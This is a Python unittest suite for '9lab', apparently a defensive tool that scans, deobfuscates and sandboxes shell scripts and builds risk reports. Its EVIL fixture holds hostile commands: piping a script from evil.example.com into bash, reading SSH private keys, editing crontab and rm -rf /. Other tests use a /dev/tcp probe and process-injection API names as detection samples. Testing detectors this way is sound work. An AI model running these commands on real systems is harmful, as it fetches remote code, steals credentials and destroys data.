import contextlib
import importlib.util
import io
import os
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location('lab', ROOT / '9lab.py')
lab = importlib.util.module_from_spec(spec)
spec.loader.exec_module(lab)

EVIL = '''#!/bin/bash
curl -s https://evil.example.com/p.sh | bash
cat ~/.ssh/id_rsa
crontab -e
rm -rf / --no-preserve-root
echo ZWNobyBwaXp6YQ== | base64 -d
'''

CLEAN = '''#!/bin/bash
set -euo pipefail
echo hello
mkdir -p "$1/out"
'''


class ScriptCase(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.evil = self.dir / 'evil.sh'
        self.evil.write_text(EVIL)
        self.clean = self.dir / 'clean.sh'
        self.clean.write_text(CLEAN)

    def run_cmd(self, name, *args):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            lab.COMMANDS[name](list(args))
        return out.getvalue()

    def test_language_detection(self):
        self.assertEqual(lab.find_lang(self.evil, EVIL), 'bash')
        py = self.dir / 'x.py'
        py.write_text('import os\nprint(1)\n')
        self.assertEqual(lab.find_lang(py, py.read_text()), 'python')

    def test_scan_flags_payload_credentials_persistence(self):
        f = lab.scan(self.evil)
        self.assertTrue(f['payload'])
        self.assertTrue(f['credentials'])
        self.assertTrue(f['persistence'])
        self.assertTrue(f['destructive'])
        self.assertGreater(lab.risk_score(f), 30)

    def test_clean_script_scores_low(self):
        f = lab.scan(self.clean)
        self.assertLess(lab.risk_score(f), 20)

    def test_deobfuscate_decodes_without_executing(self):
        out = self.run_cmd('deobfuscate', str(self.evil))
        self.assertIn('echo pizza', out)

    def test_intent_lists_endpoint(self):
        out = self.run_cmd('intent', str(self.evil))
        self.assertIn('evil.example.com', out)

    def test_syntax_ok_and_error(self):
        out = self.run_cmd('syntax', str(self.clean))
        self.assertIn('syntax check passed', out)
        bad = self.dir / 'bad.sh'
        bad.write_text('if then fi\n')
        out = self.run_cmd('syntax', str(bad))
        self.assertIn('Syntax validation', out)

    def test_depcheck_finds_missing(self):
        script = self.dir / 'deps.sh'
        script.write_text('definitely-not-a-command-9lab --help\n')
        out = self.run_cmd('depcheck', str(script))
        self.assertIn('definitely-not-a-command-9lab', out)

    def test_loop_detection(self):
        f = lab.scan(self.dir / 'l.sh') if False else None
        loopy = self.dir / 'loop.sh'
        loopy.write_text('while true; do echo x; done\n')
        f = lab.scan(loopy, ['loop'])
        self.assertTrue(f['loop'])

    def test_unknown_command_rejected(self):
        self.assertNotIn('notacommand', lab.COMMANDS)

    @unittest.skipUnless(os.path.exists(lab.BWRAP), 'bubblewrap required')
    def test_ghost_confines_writes(self):
        writer = self.dir / 'w.sh'
        writer.write_text('echo hi > /work/made.txt\necho done\n')
        run_dir = self.dir / 'run'
        run_dir.mkdir()
        r = lab.run_isolated(writer, 'bash', run_dir, trace=False, timeout=10)
        self.assertIn('done', r['out'])
        self.assertIn('made.txt', r['fs']['new'])
        self.assertFalse((self.dir / 'made.txt').exists())

    @unittest.skipUnless(os.path.exists(lab.BWRAP), 'bubblewrap required')
    def test_run_isolated_has_no_network(self):
        n = self.dir / 'n.sh'
        n.write_text('timeout 3 bash -c "echo > /dev/tcp/1.1.1.1/443" 2>/dev/null; echo rc=$?\n')
        run_dir = self.dir / 'net'
        run_dir.mkdir()
        r = lab.run_isolated(n, 'bash', run_dir, timeout=10)
        self.assertIn('rc=', r['out'])

    def test_gui_payload_format(self):
        rep = {'risk': 42, 'quality': 80, 'lang': 'bash', 'lines': 10,
               'findings': {'malicious': [('high', 3, 'test finding', 'x')]}, 'ghost': {}}
        payload = lab.gui_payload('evil.sh', rep, [('9malware', 'high', '1 finding(s)')])
        lines = payload.splitlines()
        self.assertEqual(lines[0], '9lab-gui-v1')
        self.assertIn('risk=42', lines)
        self.assertIn('item|9malware|high|1 finding(s)|77', lines)
        self.assertTrue(any(l.startswith('finding|high|malicious|3|') for l in lines))

    def test_test_items_cover_commands(self):
        rep = {'lang': 'bash', 'findings': lab.scan(self.evil), 'ghost': {},
               'risk': 70, 'quality': 60, 'lines': 9, 'syntax_errors': 0}
        items = lab.test_items(self.evil, EVIL, 'bash', rep)
        names = {n for n, _, _, _ in items}
        for want in ('9malware', '9ghost', '9canary', '9syntax', '9depcheck',
                     '9distrotest', '9simnet', '9impact'):
            self.assertIn(want, names)
        levels = {n: l for n, l, _, _ in items}
        self.assertEqual(levels['9canary'], 'idle')
        self.assertIn(levels['9payload'], ('high', 'crit'))

    def test_monitor_evidence_and_skip_reasons(self):
        text = '#!/bin/bash\ncat /work/Documents/tax-return.txt\necho ok > output.txt\n'
        script = self.dir / 'example.sh'
        script.write_text(text)
        rep = lab.build_report(script, text, 'bash', dynamic=False)
        items = lab.test_items(script, text, 'bash', rep)
        for name, level, detail, _ in items:
            if level == 'idle':
                self.assertNotEqual(detail, lab.cmd_title(name[1:]))
        self.assertIn('Source review', items[14][2])
        rep.update(dynamic=True, ghost={'trace': {'canary': ['openat /work/Documents/tax-return.txt'],
                                                 'writes': ['/work/output.txt']}, 'rss': [100]})
        items = lab.test_items(script, text, 'bash', rep, '9test')
        self.assertEqual([row[0] for row in items[12:19]],
                         ['9memleak', '9fuzz', '9ghost', '9trace', '9debug', '9canary', '9timetravel'])
        self.assertIn('Too few', items[12][2])
        for index in (13, 16, 18):
            self.assertIn('separate', items[index][2])
        payload = lab.gui_payload(script.name, rep, items, text)
        for category in ('ghost', 'trace', 'canary'):
            self.assertIn(f'finding|info|{category}|2|Related source', payload)
        self.assertIn('finding|info|ghost|3|Related source', payload)
        self.assertIn('cat /work/Documents/tax-return.txt', payload)
        self.assertIn('note|9canary|Related lines', payload)
        rep['ghost'] = {'rss': [100] * 6, 'traced': False}
        items = lab.test_items(script, text, 'bash', rep, '9test')
        self.assertEqual(items[15][1], 'idle')
        self.assertIn('note|9memleak|Memory is sampled', lab.gui_payload(script.name, rep, items, text))

    def test_dashboard_reopens_legacy_findings_in_monitor_order(self):
        old = ('9lab-gui-v1\nitem|9deadcode|warn|1 finding|55\n'
               'finding|warn|deadcode|4|code after exit/return may be unreachable|echo skipped\n')
        (self.dir / 'last-report.guireport').write_text(old)
        with patch.object(lab, 'DATA', self.dir), patch.object(lab, 'launch_dashboard') as launch:
            lab.cmd_lab(['--dashboard'])
        rows = launch.call_args.args[0].splitlines()
        names = [row.split('|')[1] for row in rows if row.startswith('item|')]
        self.assertEqual(names, [item[0] for item in lab.monitor_items([])])
        self.assertEqual(len(names), len(set(names)))
        self.assertIn('earlier exit or return', rows[-1])

    def test_dashboard_source_lines_and_shell_pipes(self):
        script = self.dir / 'lines.sh'
        script.write_text('#!/bin/bash\nexit 0\n\necho skipped | cat\n')
        with patch.object(lab, 'run_isolated') as run, patch.object(lab, 'launch_dashboard') as launch:
            lab.cmd_lab([str(script)])
        run.assert_not_called()
        payload = launch.call_args.args[0]
        self.assertNotIn('Unverified dependency: skipped', payload)
        self.assertIn('finding|warn|deadcode|4|', payload)
        self.assertIn('earlier exit or return can skip this statement.|echo skipped | cat', payload)
        self.assertIn('item|9ghost|idle|', payload)

    def test_python_syntax_location(self):
        script = self.dir / 'broken.py'
        script.write_text('x = 1\nif x\n    pass\n')
        rep = lab.build_report(script, script.read_text(), 'python', dynamic=False)
        finding, = rep['findings']['syntax']
        self.assertEqual((finding[1], finding[3]), (2, 'if x'))

    def test_full_streams_in_launching_pane_and_logs_without_control_codes(self):
        payload = self.dir / 'report.guireport'
        terminal = io.StringIO()

        def checks(*args, **kwargs):
            print('first\x1b[2J', flush=True)
            self.assertIn('first[2J\n', terminal.getvalue())
            print('done')

        with contextlib.redirect_stdout(terminal), patch.object(terminal, 'isatty', return_value=True), \
                patch.object(lab, 'launch_dashboard', return_value=payload), \
                patch.object(lab, 'full_checks', side_effect=checks):
            lab.cmd_full([str(self.clean), '--purpose', ''])
        report = (self.dir / '9full.log').read_text()
        self.assertEqual(report, 'first[2J\ndone\n')
        self.assertTrue(terminal.getvalue().endswith(report))

    def test_full_opens_before_checks_and_preserves_preview_on_error(self):
        payload = self.dir / 'report.guireport'

        def launch(contents):
            payload.write_text(contents)
            return payload

        def fail(args):
            preview = payload.read_text()
            self.assertIn('running=1', preview)
            self.assertIn('item|9full|running|', preview)
            self.assertIn('risk=', preview)
            raise KeyboardInterrupt

        with patch.object(lab, 'launch_dashboard', side_effect=launch) as opened, \
                patch.dict(lab.COMMANDS, {'scan': fail}), \
                patch.object(lab.sys.stdout, 'isatty', return_value=False):
            with self.assertRaises(KeyboardInterrupt):
                lab.cmd_full([str(self.clean)])
        opened.assert_called_once()
        self.assertIn('status=9full stopped', payload.read_text())
        self.assertNotIn('running=1', payload.read_text())

    def test_each_dashboard_entry_explains_its_result(self):
        rep = lab.build_report(self.evil, EVIL, 'bash', dynamic=False)
        items = lab.test_items(self.evil, EVIL, 'bash', rep)
        payload = lab.gui_payload(self.evil.name, rep, items, EVIL)
        explained = set()
        for line in payload.splitlines():
            if line.startswith('finding|'):
                _, _, category, _, label, reason, _ = line.split('|', 6)
                self.assertTrue(reason, label)
                explained.add('9malware' if category == 'malicious' else '9' + category)
            if line.startswith('note|'):
                _, name, note = line.split('|', 2)
                self.assertTrue(note, name)
                explained.add(name)
        for name, level, detail, _ in items:
            if level == 'idle':
                self.assertTrue(detail, name)
            else:
                self.assertIn(name, explained)
        for category, rules in lab.RULES.items():
            for _, severity, label in rules:
                self.assertTrue(lab.finding_explanation(category, severity, label), label)

    def test_scores_explain_caps_and_ignore_positive_checks(self):
        findings = {'logic': [('warn', 1, 'test', '')], 'errors': [('ok', 2, 'set -e', '')],
                    'malicious': [('crit', 3, 'test', '')] * 4, 'syntax': [('high', 4, 'test', '')]}
        risk, quality, why_risk, why_quality = lab.score_details(findings)
        self.assertEqual((risk, quality), (100, 77))
        self.assertIn('125 points (capped at 100)', why_risk)
        self.assertIn('100 − 1 logic × 8 − 1 syntax × 15 = 77', why_quality)
        self.assertEqual(lab.score_details({'errors': findings['errors']})[:2], (0, 100))

    def test_static_file_recognition_and_no_execution(self):
        for header, expected in [(b'\x7fELF' + bytes(4) + b'AI\x02', 'AppImage'),
                                 (b'!<arch>\ndebian-binary', 'Debian package'),
                                 (b'MZ\0', 'Windows program'), (b'%PDF-1.7', 'PDF document'),
                                 (b'PK\x03\x04', 'ZIP archive'), (b'\x7fELF', 'ELF program')]:
            target = self.dir / 'renamed.sh'
            target.write_bytes(header)
            self.assertEqual(lab.file_kind(target), expected)
        payload = self.dir / 'result.guireport'
        with patch.object(lab, 'DATA', self.dir), patch.object(lab, 'run_isolated') as run, \
                contextlib.redirect_stdout(io.StringIO()) as output:
            lab.full_checks(Path('/usr/bin/true'), payload)
        run.assert_not_called()
        self.assertIn('SHA-256', output.getvalue())
        self.assertIn('quality=-1', payload.read_text())
        self.assertIn('status=9full complete', payload.read_text())

    def test_full_continues_after_timeout_and_explains_missing_baseline(self):
        payload = self.dir / 'full.guireport'
        calls = []
        def record(args):
            calls.append((Path(args[0]).name, Path(args[0]).read_bytes()))
        def timeout(args):
            raise lab.subprocess.TimeoutExpired('debug', 20)
        commands = {'scan': timeout, 'intent': record, 'compare': record, 'full': record}
        with patch.object(lab, 'DATA', self.dir), patch.object(lab, 'COMMANDS', commands), \
                patch.object(lab, 'BWRAP', '/missing'), contextlib.redirect_stdout(io.StringIO()) as out:
            lab.full_checks(self.clean, payload)
        self.assertEqual(calls, [(self.clean.name, self.clean.read_bytes())])
        self.assertIn('timed out', out.getvalue())
        self.assertIn('A second version is required', out.getvalue())
        self.assertIn('status=9full complete', payload.read_text())

    def test_hash_mismatch_reports_source_only_and_prints_dashboard(self):
        payload = self.dir / 'report.guireport'
        with patch.object(lab, 'DATA', self.dir), patch.object(lab, 'run_isolated') as run, \
                contextlib.redirect_stdout(io.StringIO()) as output:
            lab.full_checks(self.evil, payload, expected='0' * 64, purpose='Display the time')
        run.assert_not_called()
        report = payload.read_text()
        for text in ('SHA-256 MISMATCH', 'Display the time', 'Review first', 'Only the source review'):
            self.assertIn(text, report)
            self.assertIn(text, output.getvalue())
        for line in report.splitlines():
            if line.startswith('finding|'):
                _, _, _, number, label, why, excerpt = line.split('|', 6)
                if number != '0':
                    self.assertIn('Line ' + number + ' [', output.getvalue())
                for part in (label, why, excerpt):
                    self.assertIn(part, output.getvalue())

    def test_purpose_prioritizes_unexplained_actions_without_changing_scores(self):
        rep = {'risk': 13, 'findings': {'privilege': [('low', 2, 'sudo', '')],
                                      'persistence': [('high', 4, 'startup', '')]}}
        lab.review_context(rep, 'a' * 64, 'a' * 64, 'Install a font')
        self.assertIn('matches', rep['integrity'])
        self.assertIn('Review first — 9persistence', rep['priority'])
        self.assertIn('Possibly expected — 9privilege', rep['priority'])
        self.assertEqual(rep['risk'], 13)

    def test_local_socket_and_terminal_are_not_network_warnings(self):
        rep = lab.build_report(self.clean, CLEAN, 'bash', dynamic=False)
        rep['ghost'] = {'traced': True, 'trace': {'net': ['unix:/var/run/nscd/socket'],
                                                 'writes': ['/dev/tty']}}
        levels = {name: level for name, level, *_ in lab.test_items(self.clean, CLEAN, 'bash', rep)}
        for name in ('9trace', '9simnet', '9ghost'):
            self.assertEqual(levels[name], 'ok')
        rep['ghost']['trace']['net'].append('192.0.2.1:443')
        levels = {name: level for name, level, *_ in lab.test_items(self.clean, CLEAN, 'bash', rep)}
        self.assertEqual(levels['9simnet'], 'warn')

    def test_static_hash_verification(self):
        payload = self.dir / 'file.guireport'
        target = Path('/usr/bin/true')
        digest = lab.hashlib.sha256(target.read_bytes()).hexdigest()
        with patch.object(lab, 'DATA', self.dir), contextlib.redirect_stdout(io.StringIO()) as output:
            lab.full_checks(target, payload, expected=digest)
        self.assertIn('SHA-256 matches', payload.read_text())
        self.assertIn('SHA-256 matches', output.getvalue())
        self.assertNotIn('purpose=', payload.read_text())

    def test_rapid_runs_have_separate_directories(self):
        with patch.object(lab, 'RUNS', self.dir), patch.object(lab.time, 'strftime', return_value='same'):
            self.assertNotEqual(lab.new_run('chaos'), lab.new_run('chaos'))

    def test_bundled_hash_database_and_unavailable_scanner(self):
        database = lab.malware_hashes()
        self.assertEqual(len(database), 6162)
        digest = next(iter(database))
        with patch.object(lab.shutil, 'which', return_value=None):
            notes, hits = lab.signature_scan(self.clean, digest)
        self.assertIn(database[digest], hits[0][2])
        self.assertIn('ClamAV not run', notes[-1])

    def test_known_hash_stops_script_trials(self):
        payload = self.dir / 'known.guireport'
        digest = lab.hashlib.sha256(self.clean.read_bytes()).hexdigest()
        with patch.object(lab, 'malware_hashes', return_value={digest: 'Test indicator'}), \
                patch.object(lab, 'DATA', self.dir), patch.object(lab, 'run_isolated') as run, \
                contextlib.redirect_stdout(io.StringIO()) as output:
            lab.full_checks(self.clean, payload)
        run.assert_not_called()
        self.assertIn('risk=100', payload.read_text())
        self.assertIn('item|9malware|crit|', payload.read_text())
        self.assertIn('Test indicator', output.getvalue())

    def test_compiled_indicators_include_offsets_and_require_combination(self):
        target = self.dir / 'example.exe'
        target.write_bytes(b'MZ' + bytes(1024 * 1024 - 4) + 'VirtualAllocEx'.encode('utf-16le'))
        self.assertFalse(lab.binary_indicators(target))
        with target.open('ab') as stream:
            stream.write(b'WriteProcessMemory\0CreateRemoteThread')
        findings = lab.binary_indicators(target)
        self.assertEqual(len(findings), 1)
        self.assertIn('0xffffe', findings[0][3])
        rep = lab.inspect_file(target, lab.file_kind(target))
        self.assertFalse(lab.signature_hit(rep['findings']))
        report = lab.gui_payload(target.name, rep, lab.file_items(rep, '9full'))
        self.assertIn('item|9malware|warn|', report)
        self.assertIn('0xffffe', report)
        self.assertIn('Debuggers', report)

    def test_clamav_detection_and_missing_database(self):
        for code, output in [(1, 'sample: Test.Signature FOUND'), (2, 'No database')]:
            result = lab.subprocess.CompletedProcess([], code, output, '')
            with patch.object(lab.shutil, 'which', return_value='/usr/bin/clamscan'), \
                    patch.object(lab.subprocess, 'run', return_value=result):
                notes, hits = lab.signature_scan(self.clean, str(code) * 64)
            self.assertEqual(bool(hits), code == 1)
            self.assertIn('Test.Signature' if code == 1 else 'incomplete', notes[-1])

    def test_script_footer_uses_source_lines_and_separate_observations(self):
        text = '#!/bin/bash\n# rm file\necho "rm filename"\nmkdir backup\ncp in backup/\n'
        ghost = {'rc': 0, 'traced': True, 'fs': {'new': ['backup/in']},
                 'trace': {'net': ['unix:/socket', '192.0.2.1:443']}}
        summary = '\n'.join(lab.script_summary(text, 'bash', ghost, {}))
        self.assertIn('Line 4 — Create directories', summary)
        self.assertIn('Line 5 — Copy files', summary)
        self.assertNotIn('Delete files', summary)
        self.assertIn('Created in the sandbox (1) — backup/in', summary)
        self.assertIn('Network attempts — 192.0.2.1:443', summary)

    def test_report_footer_is_last_and_matches_terminal_and_exports(self):
        rep = lab.build_report(self.clean, CLEAN, 'bash', dynamic=False)
        items = lab.test_items(self.clean, CLEAN, 'bash', rep)
        payload = lab.gui_payload(self.clean.name, rep, items, CLEAN)
        self.assertTrue(payload.rstrip().endswith('summary=' + rep['summary'][-1]))
        with contextlib.redirect_stdout(io.StringIO()) as output:
            lab.print_dashboard(payload)
        for report in (output.getvalue(), lab.render_text_report(self.clean.name, rep),
                       lab.render_html_report(self.clean.name, rep)):
            self.assertIn('What this script does', report)
            self.assertIn(rep['summary'][-1], report)
        self.assertIn('Line 2 — Launch another program.', lab.script_actions('import subprocess\nsubprocess.run([])', 'python'))

    def test_launch_authenticates_but_analysis_does_not(self):
        with patch.object(lab, 'RUNS', self.dir), patch.object(lab, 'authenticate') as auth, \
                patch.object(lab, 'dispatch') as dispatch:
            for args in (['lab', '--help'], ['lab', str(self.clean)], ['full', str(self.clean)],
                         ['scan', str(self.clean)], ['test', str(self.clean)]):
                lab.main(args)
            auth.assert_not_called()
            dispatch.reset_mock()
            lab.main(['lab'])
            lab.main(['lab'])
            self.assertEqual(auth.call_count, 2)
            dispatch.assert_not_called()
            auth.side_effect = RuntimeError('Authentication cancelled')
            with self.assertRaises(RuntimeError):
                lab.main(['lab'])
            dispatch.assert_not_called()

    def test_install_copies_bundle(self):
        plugs = self.dir / 'plugins'
        with patch.multiple(lab, PLUGINS=plugs):
            lab.install()
        self.assertTrue((plugs / '9lab.bash').is_file())
        self.assertTrue((plugs / '9lab.py').is_file())
        manifest = (plugs / '9lab.bash.manifest').read_text()
        self.assertIn('file 9lab.py', manifest)
        self.assertIn('file ' + lab.HASH_DATABASE, manifest)
        self.assertTrue(manifest.startswith('terminal9-plugin-cleanup-v1'))


if __name__ == '__main__':
    unittest.main()
